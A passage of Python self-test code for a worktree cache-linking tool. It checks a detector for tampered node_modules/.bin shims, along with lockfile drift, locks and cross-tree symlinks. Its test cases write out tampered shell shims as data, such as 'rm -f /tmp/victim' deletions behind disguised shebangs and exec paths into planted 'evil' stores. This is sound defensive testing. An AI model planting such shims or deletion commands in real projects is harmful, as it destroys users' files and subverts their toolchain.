        ('a shebang cut by a NUL byte is read', '#!/bin/sh' + chr(0) + NL + '  rm -f /tmp/victim' + NL, 1),
        ('a space and a NUL after the shebang is read', '#! /bin/sh' + chr(0) + NL + '  rm -f /tmp/victim' + NL, 1),
        ('a non-sh shebang naming basedir is read', '#!/usr/bin/env node' + NL + '  rm -f ' + DQ + '$basedir/victim' + DQ + NL, 1),
        ('a doubled-slash interpreter is read', '#!//bin/sh' + NL + '  rm -f /tmp/victim' + NL, 1),
        ('an interpreter path with a dot segment is read', '#!/bin/./sh' + NL + '  rm -f /tmp/victim' + NL, 1),
        ('a look-alike store with a stale target is still caught', '#!/bin/sh' + NL + '  exec node  ' + DQ + '$basedir_abs/../../../planted/node_modules/.pnpm/pkg@9.9.9/node_modules/pkg/bin/pkg.js' + DQ + ' ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + os.path.join(scratch, 'gone_tree', 'node_modules', '.pnpm', 'pkg@9.9.9', 'node_modules', 'pkg', 'bin', 'pkg.js') + NL, 1),
        ('a farm carrying only the modules record passes', '#!/bin/sh' + NL + '  exec node  ' + DQ + '$basedir_abs/../../../modonly/node_modules/.pnpm/pkg@1.0.0/node_modules/pkg/bin/pkg.js' + DQ + ' ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + os.path.join(modonly_entry, 'pkg.js') + NL, 0),
        ('a re-exec beside the shim with a stale target is caught', '#!/bin/sh' + NL + '  exec node  ' + DQ + '$basedir/reexec.js' + DQ + ' ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + os.path.join(scratch, 'gone_tree', 'node_modules', 'pkg', 'bin', 'pkg.js') + NL, 1),
        ('a store shape beside the shim is caught', '#!/bin/sh' + NL + '  exec node  ' + DQ + '$basedir_abs/../../evil/.pnpm/pkg@1.0.0/node_modules/pkg/bin/pkg.js' + DQ + ' ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + os.path.join(evil_store, 'pkg.js') + NL, 1),
        ('a real entry with a stale package target passes', '#!/bin/sh' + NL + '  exec node  ' + DQ + '$basedir_abs/../pkg/bin/pkg.js' + DQ + ' ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + os.path.join(scratch, 'gone_tree', 'node_modules', 'pkg', 'bin', 'pkg.js') + NL, 0),
        ('another file in the same package with a stale target is caught', '#!/bin/sh' + NL + '  exec node  ' + DQ + '$basedir_abs/../pkg/bin/other.js' + DQ + ' ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + os.path.join(scratch, 'gone_tree', 'node_modules', 'pkg', 'bin', 'pkg.js') + NL, 1),
        ('a re-exec with a stale target behind a continuation line is caught', '#!/bin/sh' + NL + '  exec node  ' + DQ + '$basedir/reexec.js' + DQ + ' ' + DQ + '$@' + DQ + NL + 'true ' + chr(92) + NL + '# cmd-shim-target=' + os.path.join(scratch, 'gone_tree', 'node_modules', 'pkg', 'bin', 'pkg.js') + NL, 2),
        ('a same-package file outside any store with a stale target is caught', '#!/bin/sh' + NL + '  exec node  ' + DQ + '$basedir_abs/../../../planted/node_modules/pkg/bin/pkg.js' + DQ + ' ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + os.path.join(scratch, 'gone_tree', 'node_modules', 'pkg', 'bin', 'pkg.js') + NL, 1),
        ('a relative interpreter path is read', '#!' + '../' * 60 + 'bin/sh' + NL + '  rm -f /tmp/victim' + NL, 1),
        ('a truncated long-name entry passes', '#!/bin/sh' + NL + '  exec node  ' + DQ + '$basedir_abs/../' + longname + '/bin/pkg.js' + DQ + ' ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + os.path.join(longdir, 'bin', 'pkg.js') + NL, 0),
        ('a hash tail whose head is not the name is caught', '#!/bin/sh' + NL + '  exec node  ' + DQ + '$basedir_abs/../.pnpm/' + 'q' * 87 + '_' + 'a' * 32 + '/node_modules/' + 'p' * 100 + '/bin/pkg.js' + DQ + ' ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + os.path.join(badprefix, 'pkg.js') + NL, 1),
        ('a target that resolves outside the pnpm store is refused', '#!/bin/sh' + NL + '  exec node ' + DQ + '$basedir_abs/../x/bin/x.js' + DQ + ' ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=../x/bin/x.js' + NL, 1),
        ('an eighty-six character name cut at its at sign passes', '#!/bin/sh' + NL + '  exec node  ' + DQ + '$basedir_abs/../.pnpm/' + 'q' * 86 + '@_' + 'a' * 32 + '/node_modules/' + 'q' * 86 + '/bin/pkg.js' + DQ + ' ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + os.path.join(main, 'node_modules', '.pnpm', 'q' * 86 + '@_' + 'a' * 32, 'node_modules', 'q' * 86, 'bin', 'pkg.js') + NL, 0),
        ('a case-folded head of the pnpm shape is caught', '#!/bin/sh' + NL + '  exec node  ' + DQ + '$basedir_abs/../.pnpm/' + 'P' * 87 + '_' + 'a' * 32 + '/node_modules/' + 'p' * 100 + '/bin/pkg.js' + DQ + ' ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + os.path.join(casefold, 'pkg.js') + NL, 1),
        ('a tail that is not the pnpm hash is caught', '#!/bin/sh' + NL + '  exec node  ' + DQ + '$basedir_abs/../.pnpm/' + 'p' * 87 + '_' + 'z' * 32 + '/node_modules/' + 'p' * 100 + '/bin/pkg.js' + DQ + ' ' + DQ + '$@' + DQ + NL + '# cmd-shim-target=' + os.path.join(badtail, 'pkg.js') + NL, 1),
        ('a target line joined to the line above with a quiet tail is caught', good_exec + NL + 'true ' + chr(92) + NL + '# cmd-shim-target=' + os.path.join(scratch, 'gone_tree', 'node_modules', 'pkg', 'bin', 'pkg.js') + NL, 1),
    ]
    for name, text, want in cases:
        Path(os.path.join(bindir, 'tool')).write_text(text)
        got = shim_integrity(main)
        good_shape = len(got) == want and all('SHIM-INTEGRITY' in g for g in got)
        if not good_shape:
            fails += 1
        check(good_shape, 'SHIM-INTEGRITY: ' + name + ' (want ' + str(want) + ', got ' + str(len(got)) + ')')

    # a main checkout whose path carries a .pnpm segment: the farm store is the
    # .pnpm under node_modules, not that segment, so a cross-tree shim passes
    anc = os.path.join(scratch, '.pnpm', 'anext')
    anc_real = os.path.join(anc, 'node_modules', '.pnpm', 'pkg@1.0.0', 'node_modules', 'pkg')
    os.makedirs(os.path.join(anc_real, 'bin'))
    Path(os.path.join(anc_real, 'bin', 'pkg.js')).write_text('// entry')
    os.makedirs(os.path.join(anc, 'node_modules'), exist_ok=True)
    os.symlink(anc_real, os.path.join(anc, 'node_modules', 'pkg'))
    Path(os.path.join(anc, 'node_modules', '.pnpm', 'lock.yaml')).write_text('')
    anc_bin = os.path.join(anc, 'node_modules', '.bin')
    os.makedirs(anc_bin)
    Path(os.path.join(anc_bin, 'tool')).write_text(
        '#!/bin/sh' + NL + '  exec node  ' + DQ + '$basedir_abs/../pkg/bin/pkg.js' + DQ + ' ' + DQ + '$@' + DQ + NL
        + '# cmd-shim-target=' + other_tree_entry + NL)
    check(shim_integrity(anc) == [], 'SHIM-INTEGRITY: a cross-tree shim under a path carrying a .pnpm segment passes')
    # non-script entries are never read as shell
    Path(os.path.join(bindir, 'tool')).unlink(missing_ok=True)
    native = os.path.join(main, 'node_modules', 'esbuild', 'bin')
    os.makedirs(native)
    Path(os.path.join(native, 'esbuild')).write_bytes(b'\x7fELF' + b'\x00' * 64 + b'exec rm curl' + b'B' * 32)
    os.symlink('../esbuild/bin/esbuild', os.path.join(bindir, 'esbuild'))
    check(shim_integrity(main) == [], 'SHIM-INTEGRITY: a symlink to a native binary passes')
    os.remove(os.path.join(bindir, 'esbuild'))
    Path(os.path.join(bindir, 'tool')).write_text('echo hi' + NL)
    check(shim_integrity(main) == [], 'SHIM-INTEGRITY: a file with no shebang is not read as shell')
    # a named pipe under .bin is skipped before the first read: opening one
    # blocks forever, and verify runs inside wt_new
    os.mkfifo(os.path.join(bindir, "pipe"))
    check(shim_integrity(main) == [], "SHIM-INTEGRITY: a named pipe under .bin is skipped, not read")
    os.remove(os.path.join(bindir, "pipe"))
    # line endings are read as written: a file whose lines end in carriage return
    # plus newline is a normal shim, and the target comparison must not read the
    # carriage return as something appended. A file that is only carriage returns
    # is one line to the reader and is refused, which is the safe direction.
    crlf = good_exec.replace(NL, chr(13) + NL) + chr(13) + NL + ('# cmd-shim-target=' + T + NL).replace(NL, chr(13) + NL)
    Path(os.path.join(bindir, 'tool')).write_bytes(crlf.encode())
    check(shim_integrity(main) == [], 'SHIM-INTEGRITY: a shim whose lines end in carriage return plus newline passes')
    Path(os.path.join(bindir, 'tool')).write_bytes(good_exec.replace(NL, chr(13)).encode())
    check(len(shim_integrity(main)) >= 1, 'SHIM-INTEGRITY: a file of bare carriage returns has no target line and is refused')
    Path(os.path.join(bindir, 'tool')).unlink()
    check(_selftest_main_of(wt) == os.path.join(scratch, 'mainrepo') if wt else True, 'SHIM-INTEGRITY: _selftest_main_of strips exactly one /.git')
    # the caliber through the CLI, on the fixture's own linked worktree:
    # a warning that does not change the exit code, a refusal under --strict
    if wt is not None:
        shimbin = os.path.join(_selftest_main_of(wt), 'node_modules', '.bin')
        os.makedirs(shimbin, exist_ok=True)
        victim = os.path.join(shimbin, 'pkg')
        saved = Path(victim).read_text() if os.path.exists(victim) else None
        Path(victim).write_text('#!/bin/sh' + NL + 'echo replaced' + NL)
        for strict, want_rc, want_refuse in ((False, 0, False), (True, 1, True)):
            se = io.StringIO()
            with redirect_stderr(se):
                rc = cmd_verify(wt, strict=strict)
            out = se.getvalue()
            fine = rc == want_rc and ('SHIM-INTEGRITY' in out) and (('under --strict' in out) == want_refuse)
            if not fine:
                fails += 1
            check(fine, 'SHIM-INTEGRITY CLI strict=%s: rc=%d, refused=%s' % (strict, rc, 'under --strict' in out))
        if saved is None:
            os.remove(victim)
        else:
            Path(victim).write_text(saved)
    return fails

def cmd_selftest() -> int:
    """Offline assertions on a throwaway fixture under the sanctioned
    zz-selftest-* sandbox (global git hooks fail closed on commits in
    unclassifiable paths such as /tmp)."""
    ok = fail = 0

    def check(cond: bool, msg: str) -> None:
        nonlocal ok, fail
        if cond:
            ok += 1
        else:
            fail += 1
            print(f"  FAIL: {msg}")

    def _g(args: list[str], cwd: str) -> None:
        r = subprocess.run(["git", *args], cwd=cwd, capture_output=True,
                           text=True)
        if r.returncode != 0:
            raise RuntimeError(f"git {' '.join(args)}: {r.stderr.strip()}")

    global PREFIX, MAIN_ROOT, WORKTREE_SEPS, LOCK_DIR, WORKTREE_PREFIXES
    sandbox = os.path.join(PREFIX, "zz-selftest-wtlink")
    os.makedirs(sandbox, exist_ok=True)
    run = tempfile.mkdtemp(prefix="run-", dir=sandbox)
    saved = (PREFIX, MAIN_ROOT, WORKTREE_SEPS, LOCK_DIR, WORKTREE_PREFIXES)
    try:
        # fixture: a "main" repo with a node_modules farm + lockfiles, and
        # one real linked worktree under a fake _worktree root.
        main = os.path.join(run, "mainrepo")
        os.makedirs(main, exist_ok=True)
        _g(["init", "-q", "-b", "selftest"], main)
        _g(["config", "user.email", "selftest@localhost"], main)
        _g(["config", "user.name", "wt-link selftest"], main)
        for d in ("node_modules/.pnpm", "packages/webui/node_modules",
                  "target/debug/deps"):
            os.makedirs(os.path.join(main, d), exist_ok=True)
        Path(os.path.join(main, "node_modules", ".pnpm", "x.tgz")).write_text("x")
        Path(os.path.join(main, "pnpm-lock.yaml")).write_text("lockfileMarker: 1\n")
        Path(os.path.join(main, "Cargo.lock")).write_text("cargo-lock-marker\n")
        Path(os.path.join(main, "README.md")).write_text("base\n")
        # packages/webui is a real package: its package.json is tracked, so
        # its node_modules is a cache of THIS repository (a node_modules under
        # an untracked directory is an orphan and is skipped — see the
        # orphan check below).
        Path(os.path.join(main, "packages", "webui", "package.json")).write_text('{"name":"webui"}\n')
        os.makedirs(os.path.join(main, "packages", "orphan", "node_modules"), exist_ok = True)
        # commit ONLY the tracked files: the cache farm stays untracked in
        # the fixture main (a real farm is never in git), so the worktree
        # checkout leaves the link destinations free for symlinks.
        _g(["add", "README.md", "pnpm-lock.yaml", "Cargo.lock", "packages/webui/package.json"], main)
        _g(["commit", "-q", "-m", "✨ Add fixture."], main)
        wt = os.path.join(run, "base", "mainrepo", "slug1")
        _g(["worktree", "add", "-q", "-b", "slug1", wt], main)

        # patch module globals so classify/scan/lock run against the fixture
        PREFIX = os.path.join(run, "base") + os.sep
        MAIN_ROOT = run + os.sep
        WORKTREE_SEPS = PREFIX.rstrip(os.sep).count(os.sep) + 2
        WORKTREE_PREFIXES = (PREFIX,)
        LOCK_DIR = os.path.join(run, "locks")

        # 1: classify accepts the fixture shape
        got_main, reason = classify_worktree(wt)
        check(got_main == main and reason == "ok",
              f"classify: {got_main} {reason}")

        # 2: the hook entrypoint no longer links by default (private model)
        with redirect_stdout(io.StringIO()) as _so, redirect_stderr(io.StringIO()) as se:
            rc_default = cmd_worktree(wt)
        check(rc_default == 0 and "automatic cache linking is disabled" in se.getvalue(),
              f"default worktree call must skip linking: rc={rc_default} err={se.getvalue()!r}")
        for rel in ("node_modules", "packages/webui/node_modules",
                    "target/debug/deps"):
            check(not os.path.islink(os.path.join(wt, rel)),
                  f"default worktree call created a cache link: {rel}")

        # 2b: the legacy install flow links + fingerprints only when opted in
        with redirect_stdout(io.StringIO()) as _so, redirect_stderr(io.StringIO()) as _se:
            rc = cmd_worktree(wt, legacy_link=True)
        check(rc == 0, f"cmd_worktree legacy rc={rc}")

        # 3-4: the three cache symlinks exist
        linked, _skipped, _warn, total = apply_links(wt, main)
        for rel in ("node_modules", "packages/webui/node_modules",
                    "target/debug/deps"):
            check(os.path.islink(os.path.join(wt, rel)), f"missing link {rel}")
        check(total == 3 and not linked, f"total={total} linked={linked}")
        # an orphan node_modules (untracked parent) is NOT a source and is NOT linked
        check(not os.path.exists(os.path.join(wt, "packages", "orphan")),
              "orphan node_modules must not be linked into the worktree")
        check(os.path.join(main, "packages", "orphan", "node_modules") not in scan_sources(main),
              "scan_sources must skip a node_modules whose parent is untracked")
        # the two checks above are vacuous if the fixture loses this directory
        check(os.path.isdir(os.path.join(main, "packages", "orphan", "node_modules")),
              "fixture: the orphan node_modules must exist, or the checks above prove nothing")
        # a git that does not answer must not shrink the source set: fail open.
        _saved_run_git = run_git
        globals()["run_git"] = lambda _args, _cwd: None
        _se = io.StringIO()
        try:
            with redirect_stderr(_se):
                _fail_open = _parent_is_tracked(main, os.path.join(main, "packages", "orphan"))
        finally:
            globals()["run_git"] = _saved_run_git
        check(_fail_open, "a git failure must fail open (parent counted as tracked), not shrink")
        check("git ls-files failed" in _se.getvalue(),
              f"a git failure must warn on stderr: {_se.getvalue()!r}")

        # 5-6: fingerprint recorded with the real lockfile hashes
        fp = os.path.join(wt, FINGERPRINT_NAME)
        payload = json.loads(open(fp).read()) if os.path.isfile(fp) else {}
        import hashlib as _hl
        want = _hl.sha256(
            open(os.path.join(main, "pnpm-lock.yaml"), "rb").read()).hexdigest()
        files = payload.get("files", {})
        check(files.get("pnpm-lock.yaml") == want, f"pnpm hash {files}")
        check(files.get("Cargo.lock") is not None, "Cargo.lock hash absent")

        # 7-8: strict verify clean; fingerprint check clean
        problems, _t = verify_links(wt, main)
        check(not problems, f"verify problems: {problems}")
        check(check_fingerprint(wt, main) == [], "unexpected drift")

        _shim_integrity_selftest(run, wt, check)  # failures are counted by check()

        # 9: mutating the main lockfile produces an explicit drift line
        with open(os.path.join(main, "pnpm-lock.yaml"), "a") as fh:
            fh.write("changed\n")
        drifts = check_fingerprint(wt, main)
        check(len(drifts) == 1 and "pnpm-lock.yaml" in drifts[0],
              f"drift: {drifts}")

        # 9b (L98): MAIN cache sources must be real dirs, links fail loud.
        check(main_pathologies(main) == [], "healthy main flagged")
        sick = os.path.join(run, "sickrepo", "shell", "web")
        os.makedirs(sick, exist_ok=True)
        os.symlink(os.path.join(sick, "node_modules"),
                   os.path.join(sick, "node_modules"))  # self-referential
        sick_problems = main_pathologies(os.path.join(run, "sickrepo"))
        check(len(sick_problems) == 1
              and "self-referential" in sick_problems[0]
              and "MAIN-DISEASE" in sick_problems[0],
              f"self-ref link not flagged: {sick_problems}")
        abs_link = os.path.join(run, "absrepo", "shell", "web", "node_modules")
        os.makedirs(os.path.dirname(abs_link), exist_ok=True)
        os.symlink("/mnt/work/codespace/shun/shell/web/node_modules", abs_link)
        abs_problems = main_pathologies(os.path.join(run, "absrepo"))
        check(len(abs_problems) == 1 and "absolute" in abs_problems[0]
              and abs_problems[0].startswith("MAIN-DISEASE"),
              f"dangling absolute link (shun #150 shape) not flagged: {abs_problems}")

        # 10-12: non-blocking mutex — acquire, contend, release, re-acquire
        fd1 = acquire_repo_lock(main)
        check(fd1 is not None, "first acquire failed")
        check(acquire_repo_lock(main) is None, "second acquire should contend")
        os.close(fd1)
        fd2 = acquire_repo_lock(main)
        check(fd2 is not None, "re-acquire after release failed")

        # 13: cmd_worktree under a held lock exits 4 (W2-7)
        with redirect_stdout(io.StringIO()) as _so, redirect_stderr(io.StringIO()) as se:
            rc = cmd_worktree(wt, legacy_link=True)
        check(rc == RC_LOCK_BUSY and "LOCK-BUSY" in se.getvalue(),
              f"worktree under lock: rc={rc} err={se.getvalue()!r}")
        os.close(fd2)

        # 13b-13d (W3-1): installed-version identity. The fixture stands in for
        # the easy-hydro #190 R4 shape: the worktree's OWN lockfile resolves
        # 0.55.540 while the symlinked package.json (the main checkout's real
        # copy) says 0.55.539.
        pkg_dir = os.path.join(main, "node_modules", "@celestia-island", "hikari")
        os.makedirs(pkg_dir, exist_ok=True)
        with open(os.path.join(pkg_dir, "package.json"), "w") as fh:
            json.dump({"name": "@celestia-island/hikari", "version": "0.55.539"}, fh)
        check(check_installed_versions(wt) == [],
              f"version drift reported with no worktree lockfile: {check_installed_versions(wt)}")
        # A non-semver specifier (git / link) is not a version: comparing it
        # against a manifest would red chest's `arona-ui` on every run.
        Path(os.path.join(wt, "pnpm-lock.yaml")).write_text(
            "packages:\n\n  '@celestia-island/hikari@git+https://example.invalid/r.git':\n"
            "    resolution: {integrity: sha512-x}\n")
        check(check_installed_versions(wt) == [],
              f"a git specifier was compared as a version: {check_installed_versions(wt)}")
        Path(os.path.join(wt, "pnpm-lock.yaml")).write_text(
            "packages:\n\n  '@celestia-island/hikari@0.55.540':\n"
            "    resolution: {integrity: sha512-x}\n")
        drifts = check_installed_versions(wt)
        check(len(drifts) == 1 and "0.55.539" in drifts[0]
              and "0.55.540" in drifts[0], f"version drift missed: {drifts}")
        Path(os.path.join(wt, "pnpm-lock.yaml")).write_text(
            "packages:\n\n  '@celestia-island/hikari@0.55.539':\n"
            "    resolution: {integrity: sha512-x}\n")
        check(check_installed_versions(wt) == [],
              f"matching version flagged: {check_installed_versions(wt)}")
        # The installed copy is what a build reads through the symlink: replace
        # the main-side manifest and the same lockfile now agrees — this is the
        # "re-install decided the state" half of the incident.
        with open(os.path.join(pkg_dir, "package.json"), "w") as fh:
            json.dump({"name": "@celestia-island/hikari", "version": "0.55.540"}, fh)
        Path(os.path.join(wt, "pnpm-lock.yaml")).write_text(
            "packages:\n\n  '@celestia-island/hikari@0.55.540':\n"
            "    resolution: {integrity: sha512-x}\n")
        check(check_installed_versions(wt) == [],
              f"re-installed copy still drifts: {check_installed_versions(wt)}")

        # 13e-13f: the two rc lanes — a warning by default, a refusal under
        # --strict (a branch bump that has not been re-installed is legitimate).
        with open(os.path.join(pkg_dir, "package.json"), "w") as fh:
            json.dump({"name": "@celestia-island/hikari", "version": "0.55.539"}, fh)
        Path(os.path.join(wt, "pnpm-lock.yaml")).write_text(
            "packages:\n\n  '@celestia-island/hikari@0.55.540':\n"
            "    resolution: {integrity: sha512-x}\n")
        with redirect_stdout(io.StringIO()) as so, redirect_stderr(io.StringIO()) as se:
            rc = cmd_verify(wt)
        check(rc == 0 and "VERSION-DRIFT" in se.getvalue() and "cache link(s) verified" in so.getvalue(),
              f"version drift must warn on stderr and keep rc 0: rc={rc} err={se.getvalue()!r}")
        with redirect_stdout(io.StringIO()) as _so, redirect_stderr(io.StringIO()) as se:
            rc = cmd_verify(wt, strict = True)
        check(rc == 1 and "VERSION-DRIFT" in se.getvalue() and "VERIFY-FAIL" in se.getvalue(),
              f"--strict must refuse on version drift: rc={rc} err={se.getvalue()!r}")
        os.remove(os.path.join(wt, "pnpm-lock.yaml"))

        # 13g (W3-1, R2 S2-2): a DANGLING symlink is a finding, not silence.
        # The fixture replaces the manifest with a link to nothing — the shape a
        # failed re-link leaves behind — and the detector must still speak.
        with open(os.path.join(wt, "pnpm-lock.yaml"), "w") as fh:
            fh.write("packages:\n\n  '@celestia-island/hikari@0.55.540':\n"
                     "    resolution: {integrity: sha512-x}\n")
        os.remove(os.path.join(pkg_dir, "package.json"))
        os.symlink(os.path.join(pkg_dir, "gone", "package.json"), os.path.join(pkg_dir, "package.json"))
        dangling = check_installed_versions(wt)
        check(len(dangling) == 1 and "<dangling symlink>" in dangling[0],
              f"a dangling family symlink was not reported: {dangling}")
        os.remove(os.path.join(pkg_dir, "package.json"))
        os.remove(os.path.join(wt, "pnpm-lock.yaml"))

        # 13h-13r: CROSS-TREE-LINK and IN-PLACE-INSTALL on fresh worktrees of
        # the same fixture main (a lane that mutates the root farm or the root
        # link must not leak into the next one).
        #   (a) DESIGNED sharing: `packages/<pkg>/node_modules` is a symlink into
        #       the main checkout — what apply_links builds in every wt_new
        #       worktree — so its entries are the main checkout's and a relative
        #       link inside them lands in the main farm legitimately. Silent,
        #       under --strict too. (The first cut of this check flagged these:
        #       one line per family package on EVERY worktree, and --strict
        #       refusing the whole fleet. This lane is that regression guard.)
        #   (b) cross-tree: the scope is the worktree's OWN directory (it really
        #       installed), and an individual entry was rewritten to an ABSOLUTE
        #       path into the MAIN checkout's `.pnpm` farm while its siblings
        #       still point at the worktree's own. That is the erp #404 R2
        #       shape. Both sides deliberately name the SAME version: that is
        #       the blind spot #349's version compare has, so VERSION-DRIFT
        #       stays silent and only this lane can speak.
        #   (c) consistent: the worktree's own scope, every entry pointing into
        #       its OWN store — a healthy install, silent even under --strict.
        #   (d) in-place: a REAL root node_modules is a legitimate forensic mode
        #       (arona #612 / erp #404 ran their gates on a real 543 and verify
        #       answered "not a symlink", 3 x FAIL). Warning, never a refusal —
        #       not even under --strict. What lives inside is not inspected.
        main_store = os.path.join(
            main, "node_modules", ".pnpm", "@celestia-island+hikari@0.55.539",
            "node_modules", FAMILY_SCOPE.rstrip("/"), "hikari")
        os.makedirs(main_store, exist_ok = True)
        with open(os.path.join(main_store, "package.json"), "w") as fh:
            json.dump({"name": "@celestia-island/hikari", "version": "0.55.539"}, fh)
        lock_text = ("packages:\n\n  '@celestia-island/hikari@0.55.539':\n"
                     "    resolution: {integrity: sha512-x}\n")

        def _fresh_lane(slug: str) -> str:
            lane = os.path.join(run, "base", "mainrepo", slug)
            _g(["worktree", "add", "-q", "-b", slug, lane], main)
            with redirect_stdout(io.StringIO()), redirect_stderr(io.StringIO()):
                cmd_worktree(lane, legacy_link=True)
            return lane

        # (a) designed sharing: webui/node_modules is the link apply_links built.
        # Its entries are the MAIN checkout's, and a real relative link there is
        # `../../../../node_modules/.pnpm/...` — resolved against the scope it
        # lands in `<main>/node_modules/.pnpm`, which is precisely why a check
        # that looks at the entries alone flags every fresh worktree. The
        # fixture has to carry the real shape (a relative link into the main
        # farm) or the lane proves nothing.
        lane_shared = _fresh_lane("slug-shared")
        shared_node_modules = os.path.join(lane_shared, "packages", "webui", "node_modules")
        check(os.path.islink(shared_node_modules),
              f"fixture lost the designed shared-cache link: {shared_node_modules}")
        shared_scope = os.path.join(shared_node_modules, FAMILY_SCOPE.rstrip("/"))
        os.makedirs(shared_scope, exist_ok = True)
        os.symlink(
            os.path.join("..", "..", "..", "..", "node_modules", ".pnpm",
                         "@celestia-island+hikari@0.55.539", "node_modules",
                         FAMILY_SCOPE.rstrip("/"), "hikari"),
            os.path.join(shared_scope, "hikari"))
        # Witness: the entry really does resolve into the main farm — i.e. this
        # lane is the shape that must stay silent, not a shape that never fired.
        check(_inside_farm_helper(main, os.path.join(shared_scope, "hikari")),
              "fixture entry does not resolve into the main farm — the lane is vacuous")
        check(check_cross_tree_links(lane_shared, main) == [],
              f"designed sharing flagged as cross-tree: {check_cross_tree_links(lane_shared, main)}")
        with redirect_stdout(io.StringIO()) as so, redirect_stderr(io.StringIO()) as se:
            rc = cmd_verify(lane_shared, strict = True)
        check(rc == 0 and "CROSS-TREE-LINK" not in se.getvalue()
              and "cache link(s) verified" in so.getvalue(),
              f"a fresh worktree must be silent even under --strict: rc={rc} err={se.getvalue()!r}")

        def _own_scope(lane: str, extra: str = "vite") -> str:
            """Replace the shared link with the worktree's OWN node_modules dir.

            This is what a real `pnpm install` inside the worktree leaves: the
            scope is a directory of the worktree, not a link into the main
            checkout.
            """
            shared = os.path.join(lane, "packages", "webui", "node_modules")
            if os.path.islink(shared):
                os.remove(shared)
            os.makedirs(os.path.join(shared, ".pnpm"), exist_ok = True)
            scope = os.path.join(shared, FAMILY_SCOPE.rstrip("/"))
            os.makedirs(scope, exist_ok = True)
            # A sibling dependency, the way vite/vitest sit next to the family
            # packages in a real install — it proves the scope is the
            # worktree's own and not an alias of the main checkout.
            sibling = os.path.join(shared, extra)
            own_sibling = os.path.join(lane, "packages", "webui", "node_modules", ".pnpm",
                                       extra, "node_modules", extra)
            os.makedirs(own_sibling, exist_ok = True)
            os.symlink(os.path.abspath(own_sibling), sibling)
            return scope

        def _own_store(lane: str, version: str = "0.55.539") -> str:
            store = os.path.join(lane, "packages", "webui", "node_modules", ".pnpm",
                                 f"@celestia-island+hikari@{version}", "node_modules",
                                 FAMILY_SCOPE.rstrip("/"), "hikari")
            os.makedirs(store, exist_ok = True)
            with open(os.path.join(store, "package.json"), "w") as fh:
                json.dump({"name": "@celestia-island/hikari", "version": version}, fh)
            return store

        # (b) cross-tree: own scope, one entry rewritten to the main farm
        lane_x = _fresh_lane("slug-cross")
        Path(os.path.join(lane_x, "pnpm-lock.yaml")).write_text(lock_text)
        scope_x = _own_scope(lane_x)
        _own_store(lane_x)                      # the worktree HAS its own farm
        cross_link = os.path.join(scope_x, "hikari")
        # ABSOLUTE into the main checkout's store — the pnpm rewrite shape.
        os.symlink(os.path.abspath(main_store), cross_link)
        check(check_installed_versions(lane_x) == [],
              f"same-version fixture must not drift: {check_installed_versions(lane_x)}")
        crosses = check_cross_tree_links(lane_x, main)
        check(len(crosses) == 1 and crosses[0].startswith("hikari: "),
              f"cross-tree link not reported: {crosses}")
        with redirect_stdout(io.StringIO()) as so, redirect_stderr(io.StringIO()) as se:
            rc = cmd_verify(lane_x)
        check(rc == 0 and "CROSS-TREE-LINK" in se.getvalue()
              and "verify-deps-before-run" in se.getvalue()
              and "cache link(s) verified" in so.getvalue(),
              f"cross-tree link must warn on stderr and keep rc 0: rc={rc} err={se.getvalue()!r}")
        with redirect_stdout(io.StringIO()) as _so, redirect_stderr(io.StringIO()) as se:
            rc = cmd_verify(lane_x, strict = True)
        check(rc == 1 and "CROSS-TREE-LINK" in se.getvalue()
              and "VERIFY-FAIL" in se.getvalue(),
              f"--strict must refuse on a cross-tree link: rc={rc} err={se.getvalue()!r}")

        # (c) consistent: own scope, the entry points into the worktree's own store
        lane_ok = _fresh_lane("slug-own")
        Path(os.path.join(lane_ok, "pnpm-lock.yaml")).write_text(lock_text)
        scope_ok = _own_scope(lane_ok)
        own_store = _own_store(lane_ok)
        os.symlink(os.path.abspath(own_store), os.path.join(scope_ok, "hikari"))
        check(check_cross_tree_links(lane_ok, main) == [],
              f"own-store link flagged as cross-tree: {check_cross_tree_links(lane_ok, main)}")
        with redirect_stdout(io.StringIO()) as so, redirect_stderr(io.StringIO()) as se:
            rc = cmd_verify(lane_ok, strict = True)
        check(rc == 0 and "CROSS-TREE-LINK" not in se.getvalue()
              and "cache link(s) verified" in so.getvalue(),
              f"own-store link must be silent even under --strict: rc={rc} err={se.getvalue()!r}")

        # (d) in-place install: a real root node_modules instead of the link
        lane_ip = _fresh_lane("slug-inplace")
        root_link = os.path.join(lane_ip, "node_modules")
        check(os.path.islink(root_link), f"fixture root link missing: {root_link}")
        os.remove(root_link)
        os.makedirs(os.path.join(root_link, ".pnpm"), exist_ok = True)
        # The lane really installed, so its package scope is its own directory
        # too — a real root next to a shared package link is not a shape
        # `pnpm install` produces.
        os.remove(os.path.join(lane_ip, "packages", "webui", "node_modules"))
        os.makedirs(os.path.join(lane_ip, "packages", "webui", "node_modules"), exist_ok = True)
        check(in_place_install(lane_ip),
              "real root node_modules not recognised as in-place")
        problems, _t = verify_links(lane_ip, main)
        check(not any("not a symlink: node_modules" in p for p in problems),
              f"in-place install still refused: {problems}")
        with redirect_stdout(io.StringIO()) as so, redirect_stderr(io.StringIO()) as se:
            rc = cmd_verify(lane_ip)
        check(rc == 0 and "IN-PLACE-INSTALL" in se.getvalue()
              and "cache link(s) verified" in so.getvalue(),
              f"in-place install must warn on stderr and keep rc 0: rc={rc} err={se.getvalue()!r}")
        with redirect_stdout(io.StringIO()) as _so, redirect_stderr(io.StringIO()) as se:
            rc = cmd_verify(lane_ip, strict = True)
        check(rc == 0 and "IN-PLACE-INSTALL" in se.getvalue(),
              f"--strict must NOT refuse an in-place install: rc={rc} err={se.getvalue()!r}")

        # 14: cmd_verify — OK line format intact for wt_new's regex, drift
        # warns on stderr without changing rc (fingerprint still stale)
        write_fingerprint(wt, main)  # re-baseline against the mutated lock
        with redirect_stdout(io.StringIO()) as so, redirect_stderr(io.StringIO()) as _se:
            rc = cmd_verify(wt)
        check(rc == 0 and "cache link(s) verified" in so.getvalue(),
              f"verify rc={rc} out={so.getvalue()!r}")
        # and a real drift still exits 0 with a stderr warning
